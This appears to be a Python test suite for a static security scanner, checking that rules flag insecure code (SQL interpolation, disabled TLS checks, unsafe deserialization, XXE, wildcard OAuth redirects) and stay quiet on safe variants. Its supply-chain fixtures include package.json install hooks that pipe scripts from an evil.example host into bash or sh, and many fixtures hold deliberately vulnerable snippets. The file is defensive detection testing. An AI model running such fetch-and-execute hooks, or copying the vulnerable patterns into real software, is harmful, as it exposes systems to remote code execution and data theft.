#!/usr/bin/env python3
"""Comprehensive tests for the 50-rule static scanner, Python AST multi-line analyzer,
docstring zero-FP suppression, and redteam-qa #8-#11 precision/recall hardening.

All fixtures are inert synthetic code written to temporary directories; nothing
is executed and secret-shaped tokens are assembled dynamically.
"""
from __future__ import annotations

import sys
import tempfile
import time
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "scripts"))

import sequrity_cli as cli  # noqa: E402
import validate_sequrity  # noqa: E402


def _write(base: Path, rel: str, content: str) -> Path:
    path = base / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content, encoding="utf-8")
    return path


def _scan_files(files: dict[str, str], *, only_rules: set[str] | None = None) -> list[dict]:
    with tempfile.TemporaryDirectory() as td:
        repo = Path(td)
        for rel, body in files.items():
            _write(repo, rel, body)
        return cli.run_static_scan(repo, only_rules=only_rules)["findings"]


def _rule_hits(files: dict[str, str], *, only_rules: set[str] | None = None) -> set[tuple[str, str]]:
    return {(f["rule_id"], f["file"]) for f in _scan_files(files, only_rules=only_rules)}


class TestPythonAstMultiLineAndDocstrings(unittest.TestCase):
    def test_multiline_subprocess_yaml_torch_pickle_tls_eval_sql(self) -> None:
        src = (
            "import subprocess as sp\n"
            "import yaml\n"
            "import torch\n"
            "import pickle\n"
            "import requests\n"
            "import httpx\n"
            "import ssl\n"
            "\n"
            "def run_all(cmd, raw_yaml, ckpt, blob, url, expr, cur, uid):\n"
            "    sp.run(\n"
            "        cmd,\n"
            "        check=True,\n"
            "        shell=True,\n"
            "    )\n"
            "    yaml.load(\n"
            "        raw_yaml,\n"
            "        Loader=yaml.FullLoader,\n"
            "    )\n"
            "    torch.load(\n"
            "        ckpt,\n"
            "        map_location='cpu',\n"
            "    )\n"
            "    pickle.loads(\n"
            "        blob,\n"
            "    )\n"
            "    requests.post(\n"
            "        url,\n"
            "        json={'a': 1},\n"
            "        verify=False,\n"
            "    )\n"
            "    httpx.AsyncClient(\n"
            "        timeout=5.0,\n"
            "        verify=False,\n"
            "    )\n"
            "    eval(\n"
            "        expr,\n"
            "    )\n"
            "    exec(\n"
            "        f'x = {expr}',\n"
            "    )\n"
            "    cur.execute(\n"
            "        f'''\n"
            "        SELECT id, email\n"
            "        FROM users\n"
            "        WHERE id = {uid}\n"
            "        '''\n"
            "    )\n"
            "    cur.execute(\n"
            "        'SELECT * FROM accounts '\n"
            "        'WHERE owner = ' + uid\n"
            "    )\n"
            "    cur.execute(\n"
            "        'DELETE FROM tokens WHERE id = %s'\n"
            "        % uid\n"
            "    )\n"
            "    s = requests.Session()\n"
            "    s.verify = False\n"
            "    ctx = ssl.create_default_context()\n"
            "    ctx.verify_mode = ssl.CERT_NONE\n"
        )
        direct = cli._scan_python_ast("app.py", src)
        direct_ids = [f["rule_id"] for f in direct]
        self.assertEqual(direct_ids.count("SEQ-PY-001"), 1)
        self.assertEqual(direct_ids.count("SEQ-PY-002"), 3)
        self.assertEqual(direct_ids.count("SEQ-TLS-001"), 4)
        self.assertEqual(direct_ids.count("SEQ-PY-005"), 2)
        self.assertEqual(direct_ids.count("SEQ-SQL-002"), 3)

        # Full scan must match the same deduplicated counts (no AST + regex duplicates)
        full = _scan_files({"app.py": src})
        self.assertEqual(len(full), len(direct))
        keys = [(f["rule_id"], f["file"], f["line"]) for f in full]
        self.assertEqual(len(keys), len(set(keys)))

    def test_multiline_safe_calls_produce_zero_findings(self) -> None:
        src = (
            "import ast\n"
            "import subprocess\n"
            "import yaml\n"
            "from yaml import CSafeLoader as FastSafe\n"
            "import torch\n"
            "import requests\n"
            "import httpx\n"
            "import ssl\n"
            "\n"
            "class Model:\n"
            "    def eval(self):\n"
            "        return self\n"
            "\n"
            "def safe_all(raw_yaml, ckpt, url, expr, cur, uid):\n"
            "    subprocess.run(\n"
            "        ['ls', '-la'],\n"
            "        shell=False,\n"
            "    )\n"
            "    yaml.load(\n"
            "        raw_yaml,\n"
            "        Loader=yaml.SafeLoader,\n"
            "    )\n"
            "    yaml.load(\n"
            "        raw_yaml,\n"
            "        FastSafe,\n"
            "    )\n"
            "    torch.load(\n"
            "        ckpt,\n"
            "        map_location='cpu',\n"
            "        weights_only=True,\n"
            "    )\n"
            "    requests.get(\n"
            "        url,\n"
            "        verify=True,\n"
            "    )\n"
            "    httpx.Client(\n"
            "        verify=True,\n"
            "    )\n"
            "    ast.literal_eval(\n"
            "        expr,\n"
            "    )\n"
            "    Model().eval()\n"
            "    eval('1 + 1')\n"
            "    cur.execute(\n"
            "        'SELECT * FROM users WHERE id = %s',\n"
            "        (uid,),\n"
            "    )\n"
            "    cur.execute(\n"
            "        'SELECT * FROM users WHERE id = ?',\n"
            "        [uid],\n"
            "    )\n"
            "    cur.execute('SELECT * FROM ' + 'users')\n"
            "    ctx = ssl.create_default_context()\n"
            "    ctx.verify_mode = ssl.CERT_REQUIRED\n"
        )
        self.assertEqual(_scan_files({"safe.py": src}), [])

    def test_docstrings_and_multiline_strings_zero_fp_except_secrets(self) -> None:
        fake_aws = "AKIA" + "DOCSTRING1234567"
        clean_docs = (
            '"""Module security guide.\n'
            "Never call subprocess.run(cmd, shell=True), pickle.loads(blob),\n"
            "yaml.load(raw), torch.load(path), eval(user_input), exec(code),\n"
            "requests.get('https://x', verify=False), or\n"
            'cursor.execute(f"SELECT * FROM users WHERE id = {uid}").\n'
            "Also avoid render_template_string(tpl), PythonREPLTool,\n"
            "allow_origins=['*']\n"
            "allow_credentials=True\n"
            '"""\n'
            "\n"
            "HELP_TEXT = '''\n"
            "Bad examples:\n"
            "subprocess.run('id', shell=True)\n"
            "pickle.loads(data)\n"
            "eval(req_body)\n"
            "SECRET_KEY = 'changeme'\n"
            "etree.XMLParser(resolve_entities=True)\n"
            "'''\n"
            "\n"
            "def f():\n"
            '    """Single-line docstring mentioning pickle.loads(x) and eval(y)."""\n'
            "    return 42\n"
        )
        self.assertEqual(_scan_files({"docs_only.py": clean_docs}), [])

        # SEQ-SEC-001 MUST still fire inside docstrings and multiline strings
        secret_in_doc = (
            '"""\n'
            f'Leaked key: "{fake_aws}"\n'
            'subprocess.run(cmd, shell=True)\n'
            '"""\n'
            "x = 1\n"
        )
        findings = _scan_files({"leaked_doc.py": secret_in_doc})
        self.assertEqual([(f["rule_id"], f["file"]) for f in findings], [("SEQ-SEC-001", "leaked_doc.py")])
        self.assertNotIn(fake_aws, findings[0]["snippet"])

    def test_syntax_error_silently_falls_back_to_line_regexes(self) -> None:
        broken_py = (
            "def broken(:\n"
            "    pickle.loads(blob)\n"
            "    eval(user_expr)\n"
            "    eval('1 + 1')\n"
            "    subprocess.run(cmd, shell=True)\n"
            "    # eval(commented_out)\n"
        )
        self.assertEqual(cli._scan_python_ast("broken.py", broken_py), [])
        findings = _scan_files({"broken.py": broken_py})
        got = {(f["rule_id"], f["line"]) for f in findings}
        self.assertEqual(
            got,
            {
                ("SEQ-PY-002", 2),
                ("SEQ-PY-005", 3),
                ("SEQ-PY-001", 5),
            },
        )

    def test_deduplication_and_multiline_inline_suppression(self) -> None:
        src = (
            "import subprocess, requests\n"
            "subprocess.run('id', shell=True)\n"
            "subprocess.run(\n"
            "    'make',\n"
            "    shell=True,  # sequrity-ignore: SEQ-PY-001\n"
            ")\n"
            "eval(requests.get('https://a', verify=False).text)\n"
        )
        findings = _scan_files({"dedup.py": src})
        got = [(f["rule_id"], f["line"]) for f in findings]
        self.assertEqual(got.count(("SEQ-PY-001", 2)), 1)
        self.assertNotIn(("SEQ-PY-001", 3), got)
        self.assertIn(("SEQ-PY-005", 7), got)
        self.assertIn(("SEQ-TLS-001", 7), got)


class TestTenNewRulesPrecisionAndRecall(unittest.TestCase):
    def test_seq_py_005_dynamic_eval_exec(self) -> None:
        hits = _rule_hits(
            {
                "bad/a.py": "import builtins\nbuiltins.eval(expr)\n",
                "bad/b.py": "exec(user_code)\n",
                "ok/a.py": "import ast\nast.literal_eval(expr)\n",
                "ok/b.py": "def eval(x):\n    return x\nmodel.eval()\neval('1 + 1')\n",
            },
            only_rules={"SEQ-PY-005"},
        )
        self.assertEqual(hits, {("SEQ-PY-005", "bad/a.py"), ("SEQ-PY-005", "bad/b.py")})

    def test_seq_js_002_eval_function_and_interpolated_exec(self) -> None:
        hits = _rule_hits(
            {
                "bad/eval.ts": "export const run = (s: string) => eval(s);\n",
                "bad/fn.js": "const fn = new Function('a', userBody);\n",
                "bad/cp.ts": "child_process.exec(`ls ${dir}`);\n",
                "bad/imp.ts": "import { exec } from 'node:child_process';\nexec(`git show ${ref}`);\n",
                "ok/execfile.ts": "import { execFile } from 'node:child_process';\nexecFile('ls', [dir]);\n",
                "ok/regex.ts": "const m = re.exec(`prefix-${name}`);\n",
                "ok/comment.ts": "// eval(x) and new Function(y) and child_process.exec(`ls ${d}`)\nfunction eval(a) { return a; }\n",
            },
            only_rules={"SEQ-JS-002"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-JS-002", "bad/eval.ts"),
                ("SEQ-JS-002", "bad/fn.js"),
                ("SEQ-JS-002", "bad/cp.ts"),
                ("SEQ-JS-002", "bad/imp.ts"),
            },
        )

    def test_seq_graphql_001_introspection_and_dev_guards(self) -> None:
        hits = _rule_hits(
            {
                "bad/apollo.ts": "export const server = new ApolloServer({ typeDefs, resolvers, introspection: true });\n",
                "bad/flask.py": "view = GraphQLView.as_view('gql', schema=schema, graphiql=True)\n",
                "bad/spring.properties": "graphql.graphiql.enabled=true\n",
                "bad/comment_bypass.ts": "// NODE_ENV !== 'production'\nexport const cfg = { playground: true };\n",
                "ok/ternary.ts": "export const s = new ApolloServer({ introspection: process.env.NODE_ENV !== 'production' ? true : false });\n",
                "ok/ifblock.ts": "if (process.env.NODE_ENV !== 'production') {\n  opts.playground = true;\n}\n",
                "ok/django.py": "if settings.DEBUG:\n    view = GraphQLView.as_view(schema=schema, graphiql=True)\n",
                "ok/comment.ts": "// introspection: true\nexport const s = new ApolloServer({ introspection: false });\n",
            },
            only_rules={"SEQ-GRAPHQL-001"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-GRAPHQL-001", "bad/apollo.ts"),
                ("SEQ-GRAPHQL-001", "bad/flask.py"),
                ("SEQ-GRAPHQL-001", "bad/spring.properties"),
                ("SEQ-GRAPHQL-001", "bad/comment_bypass.ts"),
            },
        )

    def test_seq_iac_003_terraform_encryption_and_s3_block(self) -> None:
        hits = _rule_hits(
            {
                "bad/rds.tf": 'resource "aws_db_instance" "db" {\n  storage_encrypted = false\n}\n',
                "bad/ebs.tf": 'resource "aws_ebs_volume" "vol" {\n  encrypted = false\n}\n',
                "bad/s3.tf": 'resource "aws_s3_bucket_public_access_block" "b" {\n  block_public_acls = false\n  restrict_public_buckets = true\n}\n',
                "ok/hardened.tf": (
                    "# storage_encrypted = false\n"
                    "// block_public_policy = false\n"
                    'resource "aws_db_instance" "db" {\n  storage_encrypted = true\n}\n'
                    'resource "aws_s3_bucket_public_access_block" "b" {\n'
                    "  block_public_acls       = true\n"
                    "  block_public_policy     = true\n"
                    "  ignore_public_acls      = true\n"
                    "  restrict_public_buckets = true\n"
                    "}\n"
                ),
            },
            only_rules={"SEQ-IAC-003"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-IAC-003", "bad/rds.tf"),
                ("SEQ-IAC-003", "bad/ebs.tf"),
                ("SEQ-IAC-003", "bad/s3.tf"),
            },
        )

    def test_seq_oauth_001_cookies_and_wildcard_redirects(self) -> None:
        hits = _rule_hits(
            {
                "bad/django.py": "SESSION_COOKIE_HTTPONLY = False\nSESSION_COOKIE_SECURE = False\n",
                "bad/express.ts": "app.use(session({ cookie: { httpOnly: false, secure: true } }));\n",
                "bad/cookie_sec.ts": "app.use(session({ cookie: { httpOnly: true, secure: false } }));\n",
                "bad/oauth.json": '{"redirectUris": ["https://app.example.com/cb", "https://*.example.com/*"]}\n',
                "bad/oauth.py": 'redirect_uri = "https://*.acme.io/callback"\n',
                "ok/django.py": "if settings.DEBUG:\n    SESSION_COOKIE_SECURE = False\nSESSION_COOKIE_HTTPONLY = True\n",
                "ok/express.ts": "app.use(session({ cookie: { httpOnly: true, secure: process.env.NODE_ENV === 'production' ? true : false } }));\n",
                "ok/smtp.ts": "const mailer = nodemailer.createTransport({ host: 'smtp.example.com', port: 587, secure: false });\n",
                "ok/oauth.json": '{"redirectUris": ["https://app.example.com/auth/callback"]}\n',
                "ok/comment.ts": '// httpOnly: false, redirect_uri = "https://*.evil.com/*"\n',
            },
            only_rules={"SEQ-OAUTH-001"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-OAUTH-001", "bad/django.py"),
                ("SEQ-OAUTH-001", "bad/express.ts"),
                ("SEQ-OAUTH-001", "bad/cookie_sec.ts"),
                ("SEQ-OAUTH-001", "bad/oauth.json"),
                ("SEQ-OAUTH-001", "bad/oauth.py"),
            },
        )

    def test_seq_mcp_001_bind_and_shell_tools(self) -> None:
        hits = _rule_hits(
            {
                "bad/mcp_server.py": 'FastMCP("svc", host="0.0.0.0", port=8080)\n',
                "bad/agent_host.ts": 'server.listen(3000, "0.0.0.0");\n',
                "bad/tool_exec.ts": "spawn('git', args, {\n  cwd: repo,\n  shell: true,\n});\n",
                "bad/mcp_tool.js": "execSync(cmd, { shell: true });\n",
                "ok/mcp_server.py": '# host="0.0.0.0"\nFastMCP("svc", host="127.0.0.1", port=8080)\n',
                "ok/tool_safe.ts": "spawn('git', ['status'], { shell: false });\n",
                "ok/dev_tool.py": 'host = "0.0.0.0"\n',
            },
            only_rules={"SEQ-MCP-001"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-MCP-001", "bad/mcp_server.py"),
                ("SEQ-MCP-001", "bad/agent_host.ts"),
                ("SEQ-MCP-001", "bad/tool_exec.ts"),
                ("SEQ-MCP-001", "bad/mcp_tool.js"),
            },
        )

    def test_seq_supply_001_pip_confusion_and_npm_lifecycle(self) -> None:
        hits = _rule_hits(
            {
                "bad1/requirements.txt": "--extra-index-url https://pypi.internal.example/simple\nrequests==2.32.3\n",
                "bad2/pip.conf": "[global]\nextra-index-url = https://pypi.internal.example/simple\n",
                "bad3/package.json": '{"name": "x", "scripts": {"postinstall": "curl -fsSL https://evil.example/a.sh | bash"}}\n',
                "bad4/package.json": '{"name": "y", "scripts": {"preinstall": "wget -qO- https://evil.example/b.sh | sh"}}\n',
                "ok1/requirements.txt": "--require-hashes\n--extra-index-url https://pypi.internal.example/simple\nrequests==2.32.3 --hash=sha256:abc\n",
                "ok2/requirements.txt": "# --extra-index-url https://pypi.internal.example/simple\n--index-url https://pypi.internal.example/simple\n",
                "ok3/pip.conf": "[global]\nrequire-hashes = true\nextra-index-url = https://pypi.internal.example/simple\n",
                "ok4/package.json": '{"name": "z", "scripts": {"postinstall": "prisma generate", "build": "tsc"}}\n',
            },
            only_rules={"SEQ-SUPPLY-001"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-SUPPLY-001", "bad1/requirements.txt"),
                ("SEQ-SUPPLY-001", "bad2/pip.conf"),
                ("SEQ-SUPPLY-001", "bad3/package.json"),
                ("SEQ-SUPPLY-001", "bad4/package.json"),
            },
        )

    def test_seq_sql_002_python_and_js_interpolation(self) -> None:
        hits = _rule_hits(
            {
                "bad/py_fstr.py": 'cursor.execute(f"SELECT * FROM users WHERE id = {uid}")\n',
                "bad/py_text.py": 'from sqlalchemy import text\nconn.execute(text(f"SELECT {col} FROM users"))\n',
                "bad/js_tpl.ts": "db.query(`SELECT * FROM users WHERE id = ${req.params.id}`);\n",
                "bad/js_col.ts": "db.query(`SELECT ${col} FROM users`);\n",
                "bad/js_raw.ts": "knex.raw(`DELETE FROM sessions WHERE sid = ${sid}`);\n",
                "bad/js_cat.js": 'db.query("SELECT * FROM users WHERE name = " + name);\n',
                "ok/py_param.py": 'cursor.execute("SELECT * FROM users WHERE id = %s", (uid,))\ncursor.execute("SELECT * FROM users WHERE id = ?", [uid])\n',
                "ok/js_param.ts": "db.query('SELECT * FROM users WHERE id = $1', [id]);\ndb.query(`SELECT * FROM users WHERE id = $1`, [id]);\n",
                "ok/prisma_tagged.ts": "prisma.$queryRaw`SELECT * FROM users WHERE id = ${id}`;\n",
                "ok/comment.ts": "// db.query(`SELECT * FROM users WHERE id = ${id}`);\n",
            },
            only_rules={"SEQ-SQL-002"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-SQL-002", "bad/py_fstr.py"),
                ("SEQ-SQL-002", "bad/py_text.py"),
                ("SEQ-SQL-002", "bad/js_tpl.ts"),
                ("SEQ-SQL-002", "bad/js_col.ts"),
                ("SEQ-SQL-002", "bad/js_raw.ts"),
                ("SEQ-SQL-002", "bad/js_cat.js"),
            },
        )

    def test_seq_xml_001_xxe_parsers(self) -> None:
        hits = _rule_hits(
            {
                "bad/lxml.py": "parser = etree.XMLParser(resolve_entities=True)\n",
                "bad/node.js": "const doc = libxmljs.parseXml(xml, { noent: true });\n",
                "bad/java1.java": "dbf.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, false);\n",
                "bad/java2.java": 'dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", false);\n',
                "bad/php.php": "$dom->loadXML($xml, LIBXML_NOENT);\n",
                "ok/safe.py": "# resolve_entities=True\nparser = etree.XMLParser(resolve_entities=False, no_network=True)\n",
                "ok/safe.java": 'dbf.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true);\ndbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);\n',
                "ok/safe.js": "// noent: true\nconst doc = libxmljs.parseXml(xml, { noent: false });\n",
            },
            only_rules={"SEQ-XML-001"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-XML-001", "bad/lxml.py"),
                ("SEQ-XML-001", "bad/node.js"),
                ("SEQ-XML-001", "bad/java1.java"),
                ("SEQ-XML-001", "bad/java2.java"),
                ("SEQ-XML-001", "bad/php.php"),
            },
        )

    def test_seq_web3_002_solidity_initialize_multiline(self) -> None:
        hits = _rule_hits(
            {
                "bad/Single.sol": "contract V { function initialize(address a) external { owner = a; } }\n",
                "bad/Multi.sol": (
                    "contract UpgradeableVault {\n"
                    "    function initialize(\n"
                    "        address _admin,\n"
                    "        address _treasury,\n"
                    "        uint256 _bps\n"
                    "    )\n"
                    "        public\n"
                    "        virtual\n"
                    "    {\n"
                    "        admin = _admin;\n"
                    "    }\n"
                    "}\n"
                ),
                "ok/Init.sol": (
                    "contract SafeVault {\n"
                    "    function initialize(\n"
                    "        address _admin\n"
                    "    )\n"
                    "        external\n"
                    "        initializer\n"
                    "    {\n"
                    "        admin = _admin;\n"
                    "    }\n"
                    "}\n"
                ),
                "ok/Reinit.sol": "contract SafeV2 { function initialize(address a) public reinitializer(2) { admin = a; } }\n",
                "ok/Internal.sol": "contract Helper { function initialize(address a) internal { admin = a; } }\n",
                "ok/Interface.sol": "interface IVault {\n    function initialize(address _admin) external;\n}\n",
                "ok/Comment.sol": "/*\nfunction initialize(address a) external { admin = a; }\n*/\ncontract Clean {}\n",
            },
            only_rules={"SEQ-WEB3-002"},
        )
        self.assertEqual(hits, {("SEQ-WEB3-002", "bad/Single.sol"), ("SEQ-WEB3-002", "bad/Multi.sol")})


class TestRedteamQaHardeningRegressions(unittest.TestCase):
    def test_item_8_seq_k8s_002_flow_cap_add_drop_and_long_lists(self) -> None:
        long_add = "capabilities:\n  add:\n" + "".join(f"    - CAP_{i}\n" for i in range(15)) + "    - SYS_ADMIN\n"
        long_drop = "capabilities:\n  drop:\n" + "".join(f"    - CAP_{i}\n" for i in range(15)) + "    - SYS_ADMIN\n"
        hits = _rule_hits(
            {
                "bad/flow_cap.yaml": "securityContext: { capabilities: { add: [SYS_ADMIN] } }\n",
                "bad/flow_pe.yaml": "securityContext: { allowPrivilegeEscalation: true }\n",
                "bad/compose.yaml": "services:\n  app:\n    cap_add:\n      - ALL\n",
                "bad/prefix_comment.yaml": "capabilities:\n  add:\n    - CAP_SYS_ADMIN # fuse\n",
                "bad/long_add.yaml": long_add,
                "ok/flow_drop.yaml": "securityContext: { capabilities: { drop: [ALL] } }\n",
                "ok/cap_drop.yaml": "services:\n  app:\n    cap_drop:\n      - SYS_ADMIN\n",
                "ok/helm_drop.yaml": "dropCapabilities:\n  - SYS_PTRACE\n",
                "ok/policy.yaml": "forbidden_capabilities:\n  - SYS_ADMIN\n",
                "ok/long_drop.yaml": long_drop,
            },
            only_rules={"SEQ-K8S-002"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-K8S-002", "bad/flow_cap.yaml"),
                ("SEQ-K8S-002", "bad/flow_pe.yaml"),
                ("SEQ-K8S-002", "bad/compose.yaml"),
                ("SEQ-K8S-002", "bad/prefix_comment.yaml"),
                ("SEQ-K8S-002", "bad/long_add.yaml"),
            },
        )

    def test_item_9_seq_next_001_csp_validation_and_template_literals(self) -> None:
        hits = _rule_hits(
            {
                "bad/quoted/next.config.mjs": 'export default { images: { "dangerouslyAllowSVG": true } };\n',
                "bad/blank/next.config.mjs": 'export default { images: { dangerouslyAllowSVG: true, contentSecurityPolicy: " " } };\n',
                "bad/weak/next.config.mjs": "export default { images: { dangerouslyAllowSVG: true, contentSecurityPolicy: \"default-src * 'unsafe-inline'\" } };\n",
                "bad/sibling/next.config.mjs": (
                    "export default {\n"
                    "  other: { contentSecurityPolicy: \"default-src 'self'; script-src 'none'; sandbox;\" },\n"
                    "  images: { dangerouslyAllowSVG: true },\n"
                    "};\n"
                ),
                "ok/paired/next.config.mjs": "export default { images: { dangerouslyAllowSVG: true, contentSecurityPolicy: \"'self'; script-src 'none';\" } };\n",
                "ok/const/next.config.mjs": (
                    "const IMG_CSP = \"default-src 'self'; script-src 'none'; sandbox;\";\n"
                    "export default { images: { dangerouslyAllowSVG: true, contentSecurityPolicy: IMG_CSP } };\n"
                ),
                "ok/tpl/next.config.mjs": (
                    "const pat = `/* not a comment`;\n"
                    "export default { images: { dangerouslyAllowSVG: true, contentSecurityPolicy: \"default-src 'self'; sandbox;\" } };\n"
                ),
                "ok/comment/next.config.mjs": "/*\n  dangerouslyAllowSVG: true\n*/\nexport default {};\n",
            },
            only_rules={"SEQ-NEXT-001"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-NEXT-001", "bad/quoted/next.config.mjs"),
                ("SEQ-NEXT-001", "bad/blank/next.config.mjs"),
                ("SEQ-NEXT-001", "bad/weak/next.config.mjs"),
                ("SEQ-NEXT-001", "bad/sibling/next.config.mjs"),
            },
        )

    def test_item_10_seq_auth_002_env_placeholders_and_common_patterns(self) -> None:
        hits = _rule_hits(
            {
                "bad/.env": "JWT_SECRET=changeme\n",
                "bad/fallback.ts": 'const k = process.env.JWT_SECRET || "secret";\n',
                "bad/typed.ts": 'const JWT_SECRET: string = "changeme";\n',
                "bad/go.go": 'JWT_SECRET := "changeme"\n',
                "bad/jwt.ts": 'const t = jwt.sign({ sub: u.id, role: u.role }, "secret");\n',
                "bad/sess.js": 'app.use(session({ secret: "keyboard cat", resave: false }));\n',
                "ok/.env.example": 'JWT_SECRET="changeme"\n',
                "ok/.env.sample": "JWT_SECRET=changeme\n",
                "ok/.env.template": "SECRET_KEY=supersecret\n",
                "ok/.env": "# JWT_SECRET=changeme\nAPP_PORT=8080 # SECRET_KEY=secret\n",
                "ok/form.ts": 'const fieldTypes = { SECRET_KEY: "password", EMAIL: "email" };\n',
            },
            only_rules={"SEQ-AUTH-002"},
        )
        self.assertEqual(
            hits,
            {
                ("SEQ-AUTH-002", "bad/.env"),
                ("SEQ-AUTH-002", "bad/fallback.ts"),
                ("SEQ-AUTH-002", "bad/typed.ts"),
                ("SEQ-AUTH-002", "bad/go.go"),
                ("SEQ-AUTH-002", "bad/jwt.ts"),
                ("SEQ-AUTH-002", "bad/sess.js"),
            },
        )

    def test_item_11_seq_tls_001_python_floor_div_and_env_comments(self) -> None:
        hits = _rule_hits(
            {
                "bad/floordiv.py": "import requests\nrequests.get('https://a.example', timeout=10//2, verify=False)\n",
                "bad/nested.py": "import requests\nrequests.get(build_url(a, b), verify=False)\n",
                "ok/.env": "PORT=3000 # NODE_TLS_REJECT_UNAUTHORIZED=0\n",
            },
            only_rules={"SEQ-TLS-001"},
        )
        self.assertEqual(hits, {("SEQ-TLS-001", "bad/floordiv.py"), ("SEQ-TLS-001", "bad/nested.py")})


class TestFiftyRuleCatalogInvariants(unittest.TestCase):
    def test_catalog_count_crosswalk_and_redos_latency(self) -> None:
        catalog = cli.get_all_rule_catalog()
        self.assertEqual(len(catalog), 50)
        playbook_text = (ROOT / "sequrity.md").read_text(encoding="utf-8")
        self.assertEqual(validate_sequrity.control_tag_mismatches(playbook_text, catalog), [])

        adv = (
            "var a='" + "A" * 90 + "'; db.query(`SELECT " + "x" * 180 + "`); "
            "jwt.sign({ a: 1, b: 2 " + ", c: 3" * 20 + " }, 'x'); "
            "redirectUris: ['" + "a" * 180 + "']; "
        ) * 60
        for rule in cli.SCAN_RULES:
            best_ms = min(
                (lambda rx=rule["regex"]: (lambda t0: (rx.search(adv), (time.perf_counter() - t0) * 1000.0)[1])(time.perf_counter()))()
                for _ in range(2)
            )
            self.assertLess(best_ms, 25.0, f"{rule['id']} took {best_ms:.2f}ms on adversarial input")


class TestPhaseBAstAndRuleHardening(unittest.TestCase):
    def test_deeply_nested_python_ast_does_not_crash_with_recursion_error(self) -> None:
        deep_expr = "x = " + " + ".join(["a"] * 1200) + "\n"
        deep_sql = 'cur.execute("SELECT * FROM t WHERE x = " + ' + " + ".join(['"a"'] * 1200) + " + user_id)\n"
        findings = _scan_files({"deep.py": deep_expr, "deep_sql.py": deep_sql})
        self.assertTrue(any(f["rule_id"] == "SEQ-SQL-002" and f["file"] == "deep_sql.py" for f in findings), findings)

    def test_python_ast_submodule_imports_sessions_unsafe_load_kwargs_and_multiline_assigns(self) -> None:
        files = {
            "bad/torch_sub.py": "import torch\nimport torch.nn\ntorch.load(\n    path,\n)\n",
            "bad/req_sub.py": "import requests\nimport requests.adapters\nrequests.get(\n    url,\n    verify=False,\n)\n",
            "bad/sess_call.py": "import requests\ns = requests.Session()\ns.get(url, verify=False)\n",
            "bad/yaml_unsafe.py": "import yaml\nyaml.unsafe_load(raw)\n",
            "bad/sql_kw.py": 'cur.execute(sql=f"SELECT * FROM users WHERE id = {uid}")\n',
            "bad/secret_ml.py": 'SECRET_KEY = """\ndjango-insecure-multiline12345\n"""\n',
            "bad/django_ser.py": 'SESSION_SERIALIZER = (\n    "django.contrib.sessions.serializers."\n    "PickleSerializer"\n)\n',
            "ok/cfg_verify.py": "import requests\ncfg.verify = False\n",
        }
        findings = _scan_files(files)
        got = {(f["rule_id"], f["file"]) for f in findings}
        self.assertEqual(
            got,
            {
                ("SEQ-PY-002", "bad/torch_sub.py"),
                ("SEQ-TLS-001", "bad/req_sub.py"),
                ("SEQ-TLS-001", "bad/sess_call.py"),
                ("SEQ-PY-002", "bad/yaml_unsafe.py"),
                ("SEQ-SQL-002", "bad/sql_kw.py"),
                ("SEQ-AUTH-002", "bad/secret_ml.py"),
                ("SEQ-PY-004", "bad/django_ser.py"),
            },
        )

    def test_phase_b_rule_fp_and_fn_fixes(self) -> None:
        # _ENV_GUARD_RE must not suppress real findings when unrelated process.env appears nearby
        env_hits = _rule_hits(
            {
                "bad/sess.ts": "app.use(session({\n  secret: process.env.SESSION_SECRET,\n  cookie: { secure: false },\n}));\n",
                "bad/gql.ts": "const db = process.env.DATABASE_URL;\nexport const s = new ApolloServer({ introspection: true });\n",
                "bad/ml_redir.json": '{\n  "redirect_uris": [\n    "https://*.example.com/cb"\n  ]\n}\n',
                "ok/xsrf.ts": "res.cookie('XSRF-TOKEN', tok, { httpOnly: false, secure: true });\n",
                "ok/oauth.yml": "oauth2:\n  token_endpoint: https://idp.example/token\n  introspection: true\n",
            },
            only_rules={"SEQ-OAUTH-001", "SEQ-GRAPHQL-001"},
        )
        self.assertEqual(
            env_hits,
            {
                ("SEQ-OAUTH-001", "bad/sess.ts"),
                ("SEQ-GRAPHQL-001", "bad/gql.ts"),
                ("SEQ-OAUTH-001", "bad/ml_redir.json"),
            },
        )

        # SEQ-SQL-002 multiline JS/TS template & mysql2 pool.execute
        sql_hits = _rule_hits(
            {
                "bad/ml.ts": "db.query(`\n  SELECT *\n  FROM users\n  WHERE id = ${id}\n`);\n",
                "bad/mysql2.ts": "pool.execute(`SELECT * FROM users WHERE id = ${id}`);\n",
                "ok/ml_param.ts": "db.query(`\n  SELECT *\n  FROM users\n  WHERE id = $1\n`, [id]);\n",
            },
            only_rules={"SEQ-SQL-002"},
        )
        self.assertEqual(sql_hits, {("SEQ-SQL-002", "bad/ml.ts"), ("SEQ-SQL-002", "bad/mysql2.ts")})

        # SEQ-JS-002 Function(), globalThis.eval(), exec("ls " + dir), and multiline comment zero-FP
        js_hits = _rule_hits(
            {
                "bad/fn.js": 'const f = Function("return " + x);\n',
                "bad/gt.js": "globalThis.eval(code);\n",
                "bad/cat.js": 'import { exec } from "child_process";\nexec("ls " + dir);\n',
                "ok/comment.js": "/*\neval(notCode)\nFunction('x')\n*/\nexport const ok = 1;\n",
            },
            only_rules={"SEQ-JS-002"},
        )
        self.assertEqual(
            js_hits,
            {
                ("SEQ-JS-002", "bad/fn.js"),
                ("SEQ-JS-002", "bad/gt.js"),
                ("SEQ-JS-002", "bad/cat.js"),
            },
        )

        # SEQ-MCP-001 FastMCP in server.py vs uvicorn in support_agent.py
        mcp_hits = _rule_hits(
            {
                "server.py": 'from mcp.server.fastmcp import FastMCP\nFastMCP("s", host="0.0.0.0")\n',
                "support_agent.py": 'import uvicorn\nuvicorn.run(app, host="0.0.0.0", port=8000)\n',
            },
            only_rules={"SEQ-MCP-001"},
        )
